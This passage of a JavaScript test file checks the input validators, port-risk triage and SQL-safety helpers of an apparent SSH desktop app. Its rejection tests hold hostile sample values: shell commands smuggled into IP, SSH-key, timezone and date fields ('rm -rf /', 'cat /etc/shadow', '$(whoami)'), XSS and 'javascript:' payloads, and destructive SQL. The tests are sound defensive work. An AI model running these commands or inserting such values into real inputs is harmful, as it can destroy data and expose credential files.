  // 7. serializeEnvironment - Multi-format DevOps exports
  const sampleVars = [
    { key: 'PORT', value: '8080', scope: 'user' },
    { key: 'APP_SECRET', value: 'super-secret-token-12345', scope: 'user', isSensitive: true },
    { key: 'JAVA_HOME', value: '/usr/lib/jvm/default', scope: 'system' }
  ];

  // Dotenv (.env) format
  const dotenvOut = envUtils.serializeEnvironment(sampleVars, 'dotenv', true);
  assert.match(dotenvOut, /PORT=8080/);
  assert.match(dotenvOut, /APP_SECRET=(?:"\[REDACTED_SECRET\]"|\[REDACTED_SECRET\])/);
  assert.match(dotenvOut, /JAVA_HOME=(?:"\/usr\/lib\/jvm\/default"|\/usr\/lib\/jvm\/default)/);

  // Shell script format
  const shellOut = envUtils.serializeEnvironment(sampleVars, 'shell', true);
  assert.match(shellOut, /#!\/usr\/bin\/env bash/);
  assert.match(shellOut, /export PORT="8080"/);
  assert.match(shellOut, /export APP_SECRET="\[REDACTED_SECRET\]"/);

  // Kubernetes ConfigMap format
  const k8sOut = envUtils.serializeEnvironment(sampleVars, 'k8s', true);
  assert.match(k8sOut, /kind: ConfigMap/);
  assert.match(k8sOut, /PORT: "8080"/);

  // Docker Compose format
  const composeOut = envUtils.serializeEnvironment(sampleVars, 'compose', true);
  assert.match(composeOut, /environment:/);
  assert.match(composeOut, /- PORT=8080/);

  // JSON format
  const jsonOut = envUtils.serializeEnvironment(sampleVars, 'json', true);
  const parsedJson = JSON.parse(jsonOut);
  assert.equal(parsedJson.schema, 'sshdesktop-env-backup-v2');
  assert.equal(parsedJson.total, 3);
  assert.equal(parsedJson.variables[1].value, '[REDACTED_SECRET]');
});

test('Security Auditor utility suite: SSH public key validation, IP validation, socket risk triage, CIS benchmark scoring, and inventory export', () => {
  // 1. validateSshPublicKey - Prevents command injection and format corruption
  const validEd25519 = 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIG5NnO6a8B1h9z3p7Z8W2L3vT5eK8m9xQ4jR2y1aB9c user@workstation';
  const validRsa = 'ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC4z5p6x7y8w9v0a1b2c3d4e5f6g7h8i9j0k1l2m3n4o5p6q7r8s9t0 deploy-key';
  const validEcdsa = 'ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBE5a6b7c8d9e0f1g2h3i4 admin@infra';

  assert.equal(secAuditUtils.validateSshPublicKey(validEd25519).valid, true);
  assert.equal(secAuditUtils.validateSshPublicKey(validRsa).valid, true);
  assert.equal(secAuditUtils.validateSshPublicKey(validEcdsa).valid, true);

  // Injections and malformed keys rejected
  assert.equal(secAuditUtils.validateSshPublicKey('').valid, false);
  assert.equal(secAuditUtils.validateSshPublicKey('   ').valid, false);
  assert.match(secAuditUtils.validateSshPublicKey(`${validEd25519}\nrm -rf /`).error, /single line/);
  assert.match(secAuditUtils.validateSshPublicKey(`${validEd25519}; touch /tmp/pwn`).error, /illegal shell characters/);
  assert.match(secAuditUtils.validateSshPublicKey(`${validEd25519} \`whoami\``).error, /illegal shell characters/);
  assert.match(secAuditUtils.validateSshPublicKey('ssh-invalidadmin AAAAC3NzaC1lZDI1NTE5AAAAI').error, /Unsupported SSH key algorithm/);
  assert.match(secAuditUtils.validateSshPublicKey('ssh-ed25519 tooshort').error, /Invalid cryptographic base64/);

  // 2. validateIpAddress - Prevents firewall command breakout
  assert.equal(secAuditUtils.validateIpAddress('192.168.1.1').valid, true);
  assert.equal(secAuditUtils.validateIpAddress('10.0.0.254').valid, true);
  assert.equal(secAuditUtils.validateIpAddress('203.0.113.195').valid, true);
  assert.equal(secAuditUtils.validateIpAddress('::1').valid, true);
  assert.equal(secAuditUtils.validateIpAddress('2001:0db8:85a3:0000:0000:8a2e:0370:7334').valid, true);

  // Injections and malformed IPs rejected
  assert.equal(secAuditUtils.validateIpAddress('').valid, false);
  assert.match(secAuditUtils.validateIpAddress('192.168.1.1; rm -rf /').error, /illegal characters/);
  assert.match(secAuditUtils.validateIpAddress('10.0.0.1 && cat /etc/shadow').error, /illegal characters/);
  assert.match(secAuditUtils.validateIpAddress('127.0.0.1|whoami').error, /illegal characters/);
  assert.match(secAuditUtils.validateIpAddress('999.999.999.999').error, /Invalid IP address format/);
  assert.match(secAuditUtils.validateIpAddress('hostname.example.com').error, /Invalid IP address format/);

  // 3. classifyPortRisk - Attack surface threat categorization
  // Localhost only -> safe
  const localDb = secAuditUtils.classifyPortRisk(3306, false, 'mysqld');
  assert.equal(localDb.riskLevel, 'safe');
  assert.match(localDb.serviceName, /MySQL/);

  // Database on 0.0.0.0 -> CRITICAL
  const exposedRedis = secAuditUtils.classifyPortRisk(6379, true, 'redis-server');
  assert.equal(exposedRedis.riskLevel, 'critical');
  assert.match(exposedRedis.note, /CRITICAL/);

  const exposedDocker = secAuditUtils.classifyPortRisk(2375, true, 'dockerd');
  assert.equal(exposedDocker.riskLevel, 'critical');

  const exposedMongo = secAuditUtils.classifyPortRisk(27017, true, 'mongod');
  assert.equal(exposedMongo.riskLevel, 'critical');

  // Plaintext protocol on 0.0.0.0 -> warning
  const exposedFtp = secAuditUtils.classifyPortRisk(21, true, 'vsftpd');
  assert.equal(exposedFtp.riskLevel, 'warning');

  const exposedTelnet = secAuditUtils.classifyPortRisk(23, true, 'telnetd');
  assert.equal(exposedTelnet.riskLevel, 'warning');

  // Standard SSH on 0.0.0.0 -> normal
  const exposedSsh = secAuditUtils.classifyPortRisk(22, true, 'sshd');
  assert.equal(exposedSsh.riskLevel, 'normal');

  // 4. parseListeningSockets - Handles both root and non-root outputs cleanly
  const ssSample = [
    'State  Recv-Q Send-Q Local Address:Port Peer Address:Port Process',
    'LISTEN 0      128    0.0.0.0:22         0.0.0.0:*    users:(("sshd",pid=850,fd=3))',
    'LISTEN 0      100    0.0.0.0:6379       0.0.0.0:*    users:(("redis-server",pid=1200,fd=6))',
    'LISTEN 0      4096   127.0.0.1:3306     0.0.0.0:*    users:(("mysqld",pid=1340,fd=22))',
    'LISTEN 0      511    [::]:80            [::]:*       users:(("nginx",pid=1450,fd=7))',
    'LISTEN 0      128    *:27017            *:*          users:(("mongod",pid=1500,fd=10))',
    'LISTEN 0      128    127.0.0.1:8080     0.0.0.0:*' // Non-root output (no users column)
  ].join('\n');

  const parsedSockets = secAuditUtils.parseListeningSockets(ssSample);
  assert.equal(parsedSockets.length, 6);

  // Critical risk sockets must be sorted to the top
  assert.equal(parsedSockets[0].riskLevel, 'critical');
  assert.equal(parsedSockets[1].riskLevel, 'critical');
  const criticalPorts = parsedSockets.filter(p => p.riskLevel === 'critical').map(p => p.port);
  assert.ok(criticalPorts.includes(6379));
  assert.ok(criticalPorts.includes(27017));

  // Non-root socket parsed without crashing
  const port8080 = parsedSockets.find(p => p.port === 8080);
  assert.ok(port8080);
  assert.equal(port8080.process, 'unknown (requires root/sudo)');
  assert.equal(port8080.isExposed, false);
  assert.equal(port8080.riskLevel, 'safe');

  // 5. parseAuthorizedKeys - Key extraction and legacy insecure detection
  const authKeysSample = [
    '# DevOps deploy key',
    'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIG5NnO6a8B1h9z3p7Z8W2L3vT5eK8m9xQ4jR2y1aB9c workstation-primary',
    'ssh-dss AAAAB3NzaC1kc3MAAACBAP legacy-dsa-key-insecure',
    'ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC4z5p6x7y8w9v0a1b2c3d4e5f6g7h8i9j0k1l2m3n4o5p6q7r8s9t0 server-backup'
  ].join('\n');

  const parsedKeys = secAuditUtils.parseAuthorizedKeys(authKeysSample);
  assert.equal(parsedKeys.length, 3);
  assert.equal(parsedKeys[0].type, 'ssh-ed25519');
  assert.equal(parsedKeys[0].comment, 'workstation-primary');
  assert.equal(parsedKeys[0].isLegacyInsecure, false);
  assert.match(parsedKeys[0].fingerprint, /^SHA256:/);

  // ssh-dss marked as legacy insecure
  assert.equal(parsedKeys[1].type, 'ssh-dss');
  assert.equal(parsedKeys[1].isLegacyInsecure, true);

  // 6. computeSecurityScore - CIS weighted scoring & critical failure capping
  const checksPerfect = [
    { id: '1', category: 'ssh', title: 'SSH Root', status: 'passed', severity: 'high', description: '' },
    { id: '2', category: 'firewall', title: 'Firewall', status: 'passed', severity: 'critical', description: '' }
  ];
  const scorePerfect = secAuditUtils.computeSecurityScore(checksPerfect);
  assert.equal(scorePerfect.score, 100);
  assert.equal(scorePerfect.grade, 'A+');
  assert.equal(scorePerfect.criticalFailures, 0);

  const checksWithCriticalFail = [
    { id: '1', category: 'ssh', title: 'Empty Pwd', status: 'failed', severity: 'critical', description: '' },
    { id: '2', category: 'kernel', title: 'SYN Cookies', status: 'passed', severity: 'medium', description: '' },
    { id: '3', category: 'kernel', title: 'ASLR', status: 'passed', severity: 'high', description: '' },
    { id: '4', category: 'ssh', title: 'MaxAuth', status: 'passed', severity: 'medium', description: '' }
  ];
  const scoreCritical = secAuditUtils.computeSecurityScore(checksWithCriticalFail);
  assert.equal(scoreCritical.criticalFailures, 1);
  // Grade capped at C due to critical failure
  assert.equal(scoreCritical.grade, 'C');

  // 7. buildBlockIpCommand - Multi-backend firewall command builder
  const ufwCmd = secAuditUtils.buildBlockIpCommand('198.51.100.42', 'ufw');
  assert.equal(ufwCmd, 'sudo ufw insert 1 deny from 198.51.100.42 to any comment "Brute-force attacker"');

  const fwdCmd = secAuditUtils.buildBlockIpCommand('198.51.100.42', 'firewalld');
  assert.match(fwdCmd, /firewall-cmd --permanent --add-rich-rule/);
  assert.match(fwdCmd, /198.51.100.42/);

  const iptCmd = secAuditUtils.buildBlockIpCommand('198.51.100.42', 'iptables');
  assert.equal(iptCmd, 'sudo iptables -I INPUT -s 198.51.100.42 -j DROP');

  assert.throws(() => secAuditUtils.buildBlockIpCommand('10.0.0.1; rm -rf /', 'ufw'), /illegal characters/);

  // 8. exportSecurityInventoryToJson & exportSecurityChecksToCsv
  const inventoryJson = secAuditUtils.exportSecurityInventoryToJson(
    'prod-web-01',
    checksWithCriticalFail,
    parsedSockets,
    parsedKeys,
    [{ ip: '203.0.113.88', user: 'root', attempts: 15, time: 'Recent Attack' }]
  );
  const parsedInv = JSON.parse(inventoryJson);
  assert.equal(parsedInv.host, 'prod-web-01');
  assert.equal(parsedInv.attackSurface.totalListeningPorts, 6);
  assert.equal(parsedInv.authorizedKeys.legacyInsecureCount, 2);
  assert.equal(parsedInv.failedLoginLog.recentOffenderCount, 1);
  assert.equal(parsedInv.posture.criticalFailures, 1);

  const checksCsv = secAuditUtils.exportSecurityChecksToCsv(checksWithCriticalFail);
  assert.match(checksCsv, /ID,CIS Benchmark,Category,Severity,Status,Title,Description,Recommendation/);
  assert.match(checksCsv, /"Empty Pwd"/);
  assert.match(checksCsv, /"CRITICAL"/);
});

test('Settings Studio utility suite: timezone validation, date/time validation, wallpaper protection, backup schema validation, and markdown audit export', () => {
  // 1. validateTimezone - Prevents command injection into timedatectl
  assert.equal(settingsUtils.validateTimezone('UTC').valid, true);
  assert.equal(settingsUtils.validateTimezone('America/New_York').valid, true);
  assert.equal(settingsUtils.validateTimezone('Europe/London').valid, true);
  assert.equal(settingsUtils.validateTimezone('Asia/Tokyo').valid, true);
  assert.equal(settingsUtils.validateTimezone('Etc/GMT+5').valid, true);

  // Injections rejected
  assert.equal(settingsUtils.validateTimezone('').valid, false);
  assert.equal(settingsUtils.validateTimezone('   ').valid, false);
  assert.match(settingsUtils.validateTimezone('UTC; rm -rf /').error, /illegal characters/);
  assert.match(settingsUtils.validateTimezone('America/New_York$(whoami)').error, /illegal characters/);
  assert.match(settingsUtils.validateTimezone('UTC" && id').error, /illegal characters/);
  assert.match(settingsUtils.validateTimezone('Invalid\\Tz').error, /illegal characters/);

  // 2. validateDateTime - Prevents shell breakout in timedatectl set-time
  assert.equal(settingsUtils.validateDateTime('2026-11-17', '10:30').valid, true);
  assert.equal(settingsUtils.validateDateTime('2026-11-17', '14:45:30').valid, true);
  assert.equal(settingsUtils.validateDateTime('2026-11-17', '10:30').cleanData, '2026-11-17 10:30:00');

  // Metacharacters and out-of-range dates rejected
  assert.equal(settingsUtils.validateDateTime('', '10:30').valid, false);
  assert.match(settingsUtils.validateDateTime('2026-11-17; id', '10:30').error, /illegal characters/);
  assert.match(settingsUtils.validateDateTime('2026-11-17', '10:30 | cat /etc/passwd').error, /illegal characters/);
  assert.match(settingsUtils.validateDateTime('2026-13-01', '10:30').error, /out of realistic range/);
  assert.match(settingsUtils.validateDateTime('2026-11-17', '25:00').error, /out of range/);

  // 3. validateWallpaperUpload - LocalStorage QuotaExceededError protection
  assert.equal(settingsUtils.validateWallpaperUpload({ size: 1024 * 500, type: 'image/jpeg' }).valid, true);
  assert.equal(settingsUtils.validateWallpaperUpload({ size: 1024 * 1024, type: 'image/png' }).valid, true);
  assert.equal(settingsUtils.validateWallpaperUpload({ size: 1024 * 800, type: 'image/webp' }).valid, true);

  // Oversized files and unsupported MIME rejected
  assert.match(settingsUtils.validateWallpaperUpload({ size: 5 * 1024 * 1024, type: 'image/jpeg' }).error, /exceeds maximum size/);
  assert.match(settingsUtils.validateWallpaperUpload({ size: 1024, type: 'application/x-executable' }).error, /Unsupported image format/);

  // 4. validateWallpaperUrl - SSRF and javascript: URI rejection
  assert.equal(settingsUtils.validateWallpaperUrl('https://images.unsplash.com/photo-1234.jpg').valid, true);
  assert.equal(settingsUtils.validateWallpaperUrl('http://wallpaper.internal/bg.png').valid, true);

  assert.equal(settingsUtils.validateWallpaperUrl('').valid, false);
  assert.match(settingsUtils.validateWallpaperUrl('javascript:alert(1)').error, /Invalid protocol/);
  assert.match(settingsUtils.validateWallpaperUrl('file:///etc/passwd').error, /Invalid protocol/);
  assert.match(settingsUtils.validateWallpaperUrl('not-a-url').error, /Invalid URL/);

  // 5. validateSettingsBackupPayload - Configuration schema validation
  const validBundle = {
    version: '1.0.0',
    settings: { theme: 'light', terminalFontSize: 16, dockPosition: 'left' },
    connections: [{ id: 'srv1', name: 'Production', host: 'prod.example.com', port: 22, username: 'admin' }],
    securityPolicy: { role: 'operator', blockMetadataEgress: true }
  };
  const valRes = settingsUtils.validateSettingsBackupPayload(validBundle);
  assert.equal(valRes.valid, true);
  assert.equal(valRes.cleanData.settings.theme, 'light');
  assert.equal(valRes.cleanData.settings.terminalFontSize, 16);
  assert.equal(valRes.cleanData.connections.length, 1);
  assert.equal(valRes.cleanData.securityPolicy.role, 'operator');

  // Encrypted bundle validation
  const encBundle = {
    schema: 'sshdesktop-encrypted-v1',
    salt: [1, 2, 3, 4],
    iv: [5, 6, 7, 8],
    ciphertext: [9, 10, 11, 12]
  };
  assert.equal(settingsUtils.validateSettingsBackupPayload(encBundle).valid, true);

  // Malformed payloads rejected
  assert.equal(settingsUtils.validateSettingsBackupPayload(null).valid, false);
  assert.equal(settingsUtils.validateSettingsBackupPayload('string-not-json').valid, false);
  assert.match(settingsUtils.validateSettingsBackupPayload({ connections: 'not-an-array' }).error, /connections must be an array/);

  // 6. compareSettingsTimestamps - Concurrent modification detection
  const tLocal = '2026-11-17T10:00:00.000Z';
  const tServerOlder = '2026-11-17T09:00:00.000Z';
  const tServerNewer = '2026-11-17T11:00:00.000Z';

  assert.equal(settingsUtils.compareSettingsTimestamps(tLocal, tServerOlder), 'local_newer');
  assert.equal(settingsUtils.compareSettingsTimestamps(tLocal, tServerNewer), 'server_newer');
  assert.equal(settingsUtils.compareSettingsTimestamps(tLocal, '2026-11-17T10:00:01.000Z'), 'in_sync');

  // 7. getDefaultSettings - Factory defaults verification
  const defaults = settingsUtils.getDefaultSettings();
  assert.equal(defaults.theme, 'dark');
  assert.equal(defaults.accentColor, '#89B4FA');
  assert.equal(defaults.terminalFontSize, 14);
  assert.equal(defaults.dockPosition, 'bottom');

  // 8. exportSettingsSummaryToMarkdown - Audit documentation generation
  const summaryMd = settingsUtils.exportSettingsSummaryToMarkdown(defaults, {
    exists: true,
    path: '/home/admin/.sshdesktop/settings.json',
    size: 512,
    modified: '2026-11-17 10:00:00'
  });
  assert.match(summaryMd, /# SSH Desktop Workspace Configuration & Governance Audit/);
  assert.match(summaryMd, /\*\*Theme\*\*:\s*dark/);
  assert.match(summaryMd, /Server Settings File/);
  assert.match(summaryMd, /\/home\/admin\/\.sshdesktop\/settings\.json/);
});

test('Desktop Shell utility suite: boundary clamping, grid snapping, collision resolution, layout persistence validation, and wallpaper sanitization', () => {
  // 1. clampIconPosition - Screen boundaries & multi-monitor safety
  const normalPos = desktopUtils.clampIconPosition(200, 300, 1920, 1080, 84, 86);
  assert.equal(normalPos.x, 200);
  assert.equal(normalPos.y, 300);

  // Negative bounds clamped to left/top margins
  const negPos = desktopUtils.clampIconPosition(-100, -50, 1920, 1080, 84, 86);
  assert.equal(negPos.x, 16);
  assert.equal(negPos.y, 40);

  // Exceeding bounds clamped before bottom dock and right bezel
  const maxPos = desktopUtils.clampIconPosition(3000, 4000, 1920, 1080, 84, 86);
  assert.equal(maxPos.x, 1920 - 84 - 16);
  assert.equal(maxPos.y, 1080 - 86 - 110);

  // NaN / invalid inputs fallback safely
  const nanPos = desktopUtils.clampIconPosition(NaN, undefined, 1920, 1080, 84, 86);
  assert.equal(nanPos.x, 16);
  assert.equal(nanPos.y, 40);

  // 2. snapToGrid - Deterministic layout alignment
  const snapped = desktopUtils.snapToGrid(24 + 104 * 2 + 12, 48 + 100 * 3 - 8, 104, 100, 24, 48);
  assert.equal(snapped.col, 2);
  assert.equal(snapped.row, 3);
  assert.equal(snapped.x, 24 + 104 * 2);
  assert.equal(snapped.y, 48 + 100 * 3);

  // 3. resolveIconCollision - Automatic collision resolution
  const occupiedSlots = {
    'icon-1': { x: 24, y: 48 },
  };
  const resolved = desktopUtils.resolveIconCollision(
    24,
    48,
    occupiedSlots,
    'new-icon',
    1920,
    1080,
    104,
    100,
    24,
    48
  );
  // Slot (24, 48) is occupied, resolves to next available row in same column or next column
  assert.notDeepEqual(resolved, { x: 24, y: 48 });
  assert.equal(resolved.x, 24);
  assert.equal(resolved.y, 148);

  // If slot is free, coordinates are preserved
  const freeSlot = desktopUtils.resolveIconCollision(
    24 + 104,
    48,
    occupiedSlots,
    'new-icon',
    1920,
    1080,
    104,
    100,
    24,
    48
  );
  assert.deepEqual(freeSlot, { x: 128, y: 48 });

  // 4. autoArrangeIcons - macOS Finder-style column layout
  const mockItems = [
    { id: 'item-b', label: 'Beta Folder', kind: 'folder', size: 0 },
    { id: 'item-a', label: 'Alpha Script.sh', kind: 'file', size: 1024 },
    { id: 'item-c', label: 'Charlie Data.json', kind: 'file', size: 2048 },
  ];

  const arrangedByName = desktopUtils.autoArrangeIcons(mockItems, 1920, 1080, 104, 100, 24, 48, 'name');
  assert.ok(arrangedByName['item-a']);
  assert.ok(arrangedByName['item-b']);
  assert.ok(arrangedByName['item-c']);
  // item-a is first alphabetically, sits at (24, 48)
  assert.deepEqual(arrangedByName['item-a'], { x: 24, y: 48 });
  assert.deepEqual(arrangedByName['item-b'], { x: 24, y: 148 });

  const arrangedByKind = desktopUtils.autoArrangeIcons(mockItems, 1920, 1080, 104, 100, 24, 48, 'kind');
  // Folders first: item-b should be at top slot (24, 48)
  assert.deepEqual(arrangedByKind['item-b'], { x: 24, y: 48 });

  // 5. validateIconPositionsPayload - LocalStorage & server persistence schema sanitizer
  const corruptPayload = {
    'valid-1': { x: 100, y: 200 },
    'valid-str': { x: '150', y: '250' },
    'corrupt-nan': { x: NaN, y: 300 },
    'corrupt-neg': { x: -50, y: 200 },
    'corrupt-missing': { x: 100 },
    'corrupt-not-obj': 'bad-string',
  };
  const valResult = desktopUtils.validateIconPositionsPayload(corruptPayload, 1920, 1080);
  assert.equal(valResult.valid, true);
  assert.equal(valResult.droppedCount, 4);
  assert.deepEqual(valResult.sanitized['valid-1'], { x: 100, y: 200 });
  assert.deepEqual(valResult.sanitized['valid-str'], { x: 150, y: 250 });
  assert.equal('corrupt-nan' in valResult.sanitized, false);
  assert.equal('corrupt-neg' in valResult.sanitized, false);

  assert.equal(desktopUtils.validateIconPositionsPayload(null).valid, false);
  assert.equal(desktopUtils.validateIconPositionsPayload([1, 2, 3]).valid, false);

  // 6. clampContextMenuPosition - Viewport overflow prevention
  const clampedMenu = desktopUtils.clampContextMenuPosition(1900, 1050, 260, 520, 1920, 1080, 12);
  assert.equal(clampedMenu.x, 1920 - 260 - 12);
  assert.equal(clampedMenu.y, 1080 - 520 - 12);

  const safeMenu = desktopUtils.clampContextMenuPosition(100, 100, 260, 520, 1920, 1080, 12);
  assert.equal(safeMenu.x, 100);
  assert.equal(safeMenu.y, 100);

  // 7. normalizeMarqueeBox & isItemIntersectingMarquee - AABB drag-selection
  const invertedBox = { startX: 400, startY: 300, currentX: 100, currentY: 50 };
  const normalized = desktopUtils.normalizeMarqueeBox(invertedBox);
  assert.equal(normalized.left, 100);
  assert.equal(normalized.top, 50);
  assert.equal(normalized.right, 400);
  assert.equal(normalized.bottom, 300);
  assert.equal(normalized.width, 300);
  assert.equal(normalized.height, 250);

  // Intersects
  assert.equal(desktopUtils.isItemIntersectingMarquee({ x: 150, y: 100 }, 84, 86, normalized), true);
  // Outside
  assert.equal(desktopUtils.isItemIntersectingMarquee({ x: 500, y: 500 }, 84, 86, normalized), false);

  // 8. sanitizeWallpaperUrl - CSS injection & XSS defense
  const safeHttps = 'https://images.unsplash.com/photo-1618005182384-a83a8bd57fbe';
  assert.equal(desktopUtils.sanitizeWallpaperUrl(safeHttps), safeHttps);

  const safeDataUri = 'data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNk+A8AAQUBAScY42YAAAAASUVORK5CYII=';
  assert.equal(desktopUtils.sanitizeWallpaperUrl(safeDataUri), safeDataUri);

  // Malicious protocols rejected
  assert.notEqual(desktopUtils.sanitizeWallpaperUrl('javascript:alert(1)'), 'javascript:alert(1)');
  assert.notEqual(desktopUtils.sanitizeWallpaperUrl('data:text/html,<script>alert(1)</script>'), 'data:text/html,<script>alert(1)</script>');
  assert.notEqual(desktopUtils.sanitizeWallpaperUrl('url("); alert(1); /*'), 'url("); alert(1); /*');

  // 9. calculateDesktopStats - Desktop inventory metrics
  const stats = desktopUtils.calculateDesktopStats([
    { is_dir: true, size: 0 },
    { is_dir: true, size: 0 },
    { is_dir: false, size: 1024 * 1024 },
    { is_dir: false, size: 2 * 1024 * 1024 },
  ]);
  assert.equal(stats.totalItems, 4);
  assert.equal(stats.directories, 2);
  assert.equal(stats.files, 2);
  assert.equal(stats.totalSizeBytes, 3 * 1024 * 1024);
  assert.equal(stats.humanTotalSize, '3 MB');
});

test('Database Studio enterprise utilities: dialect identifier quoting, literal escaping, SQL statement splitting, connection string parsing, destructive query risk detection, CSV formula injection defense, and profile validation', async () => {
  // 1. sanitizeIdentifierName & escapeSqlIdentifier across dialects
  assert.equal(dbUtils.sanitizeIdentifierName('my\0_tab\nle\r'), 'my_table');
  assert.equal(dbUtils.escapeSqlIdentifier('users', 'postgresql'), '"users"');
  assert.equal(dbUtils.escapeSqlIdentifier('us"ers', 'postgresql'), '"us""ers"');
  assert.equal(dbUtils.escapeSqlIdentifier('orders', 'mysql'), '`orders`');
  assert.equal(dbUtils.escapeSqlIdentifier('ord`ers', 'mariadb'), '`ord``ers`');
  assert.equal(dbUtils.escapeSqlIdentifier('customers', 'mssql'), '[customers]');
  assert.equal(dbUtils.escapeSqlIdentifier('cust]omers', 'mssql'), '[cust]]omers]');
  assert.equal(dbUtils.escapeSqlIdentifier('sqlite_tbl', 'sqlite'), '"sqlite_tbl"');

  // 2. escapeSqlLiteral for multiple data types & dialects
  assert.equal(dbUtils.escapeSqlLiteral(null), 'NULL');
  assert.equal(dbUtils.escapeSqlLiteral(undefined), 'NULL');
  assert.equal(dbUtils.escapeSqlLiteral(true, 'postgresql'), 'TRUE');
  assert.equal(dbUtils.escapeSqlLiteral(false, 'postgresql'), 'FALSE');
  assert.equal(dbUtils.escapeSqlLiteral(true, 'mssql'), '1');
  assert.equal(dbUtils.escapeSqlLiteral(false, 'mssql'), '0');
  assert.equal(dbUtils.escapeSqlLiteral(12345), '12345');
  assert.equal(dbUtils.escapeSqlLiteral(NaN), 'NULL');
  assert.equal(dbUtils.escapeSqlLiteral(Infinity), 'NULL');
  assert.equal(dbUtils.escapeSqlLiteral("O'Reilly"), "'O''Reilly'");
  const dateObj = new Date('2026-01-01T00:00:00.000Z');
  assert.equal(dbUtils.escapeSqlLiteral(dateObj), "'2026-01-01T00:00:00.000Z'");
  assert.equal(dbUtils.escapeSqlLiteral({ role: "admin's" }), "'{\"role\":\"admin''s\"}'");

  // 3. splitSqlStatements - State machine parser with quotes, dollar quotes, comments
  const complexSql = `
    -- Line comment with semicolon;
    SELECT * FROM users WHERE note = 'quote;inside';
    /* Block comment with ; */
    INSERT INTO audit (msg) VALUES ("double;quote");
    CREATE FUNCTION get_data() RETURNS text AS $$
    BEGIN
      RETURN 'semi;inside;dollar;quote';
    END;
    $$ LANGUAGE plpgsql;
    SELECT 123;
  `;
  const statements = dbUtils.splitSqlStatements(complexSql);
  assert.equal(statements.length, 4);
  assert.match(statements[0], /^-- Line comment[\s\S]*WHERE note = 'quote;inside'$/);
  assert.match(statements[1], /INSERT INTO audit[\s\S]*VALUES \("double;quote"\)$/);
  assert.match(statements[2], /CREATE FUNCTION get_data\(\)[\s\S]*\$\$ LANGUAGE plpgsql$/);
  assert.equal(statements[3], 'SELECT 123');

  // 4. detectDestructiveQueryRisk - High/Critical risk detection
  const dropDbRisk = dbUtils.detectDestructiveQueryRisk('DROP DATABASE production;');
  assert.equal(dropDbRisk.isDestructive, true);
  assert.equal(dropDbRisk.riskLevel, 'critical');
  assert.match(dropDbRisk.warningMessage, /CRITICAL RISK/);

  const dropTableRisk = dbUtils.detectDestructiveQueryRisk('DROP TABLE users CASCADE;');
  assert.equal(dropTableRisk.isDestructive, true);
  assert.equal(dropTableRisk.riskLevel, 'critical');

  const truncateRisk = dbUtils.detectDestructiveQueryRisk('TRUNCATE TABLE logs;');
  assert.equal(truncateRisk.isDestructive, true);
  assert.equal(truncateRisk.riskLevel, 'critical');

  const unboundedDeleteRisk = dbUtils.detectDestructiveQueryRisk('DELETE FROM users;');
  assert.equal(unboundedDeleteRisk.isDestructive, true);
  assert.equal(unboundedDeleteRisk.riskLevel, 'high');
  assert.equal(unboundedDeleteRisk.operation, 'UNBOUNDED DELETE');

  const boundedDeleteRisk = dbUtils.detectDestructiveQueryRisk('DELETE FROM users WHERE id = 42;');
  assert.equal(boundedDeleteRisk.isDestructive, false);
  assert.equal(boundedDeleteRisk.riskLevel, 'none');

  const unboundedUpdateRisk = dbUtils.detectDestructiveQueryRisk('UPDATE users SET status = "inactive";');
  assert.equal(unboundedUpdateRisk.isDestructive, true);
  assert.equal(unboundedUpdateRisk.riskLevel, 'high');

  const safeSelectRisk = dbUtils.detectDestructiveQueryRisk('SELECT * FROM users WHERE active = true;');
  assert.equal(safeSelectRisk.isDestructive, false);
  assert.equal(safeSelectRisk.riskLevel, 'none');

  // 5. parseDatabaseConnectionString - Multi-dialect URI quick parser
  const pgUri = 'postgresql://admin:secret123@db.example.com:5433/mydb?sslmode=require&search_path=custom_schema';
  const parsedPg = dbUtils.parseDatabaseConnectionString(pgUri);
  assert.ok(parsedPg);
  assert.equal(parsedPg.engine, 'postgresql');
  assert.equal(parsedPg.host, 'db.example.com');
  assert.equal(parsedPg.port, 5433);
  assert.equal(parsedPg.username, 'admin');
  assert.equal(parsedPg.password, 'secret123');
  assert.equal(parsedPg.database, 'mydb');
  assert.equal(parsedPg.schema, 'custom_schema');
  assert.equal(parsedPg.useSsl, true);

  const mysqlUri = 'mysql://appuser:secPass%21@10.0.0.4:3306/ecommerce';
  const parsedMysql = dbUtils.parseDatabaseConnectionString(mysqlUri);
  assert.ok(parsedMysql);
  assert.equal(parsedMysql.engine, 'mysql');
  assert.equal(parsedMysql.username, 'appuser');
  assert.equal(parsedMysql.password, 'secPass!');
  assert.equal(parsedMysql.database, 'ecommerce');

  const redisUri = 'redis://:redisPass@127.0.0.1:6379/2';
  const parsedRedis = dbUtils.parseDatabaseConnectionString(redisUri);
  assert.ok(parsedRedis);
  assert.equal(parsedRedis.engine, 'redis');
  assert.equal(parsedRedis.port, 6379);
  assert.equal(parsedRedis.database, '2');

  const sqliteUri = 'sqlite:///var/data/production.db';
  const parsedSqlite = dbUtils.parseDatabaseConnectionString(sqliteUri);
  assert.ok(parsedSqlite);
  assert.equal(parsedSqlite.engine, 'sqlite');
  assert.equal(parsedSqlite.sqlitePath, '/var/data/production.db');

  assert.equal(dbUtils.parseDatabaseConnectionString('invalid-uri-scheme://foo'), null);
  assert.equal(dbUtils.parseDatabaseConnectionString(''), null);

  // 6. validateDbProfilePayload & validateProfilesArray
  const validProfileRaw = {
    id: 'prof-test-1',
    name: 'Production PostgreSQL',
    engine: 'postgresql',
    host: '127.0.0.1',
    port: 5432,
    username: 'postgres',
    database: 'analytics',
    useSsl: true,
  };
  const valResult = dbUtils.validateDbProfilePayload(validProfileRaw);
  assert.equal(valResult.valid, true);
  assert.equal(valResult.cleanProfile.id, 'prof-test-1');
  assert.equal(valResult.cleanProfile.engine, 'postgresql');

  assert.equal(dbUtils.validateDbProfilePayload(null).valid, false);
  assert.equal(dbUtils.validateDbProfilePayload({ id: '' }).valid, false);
  assert.equal(dbUtils.validateDbProfilePayload({ id: 'p1', name: 'n', engine: 'invalid_engine' }).valid, false);

  const arrayResult = dbUtils.validateProfilesArray([
    validProfileRaw,
    { id: 'corrupt-1' }, // Missing name & engine
    { id: 'corrupt-2', name: 'bad', engine: 'not_real' },
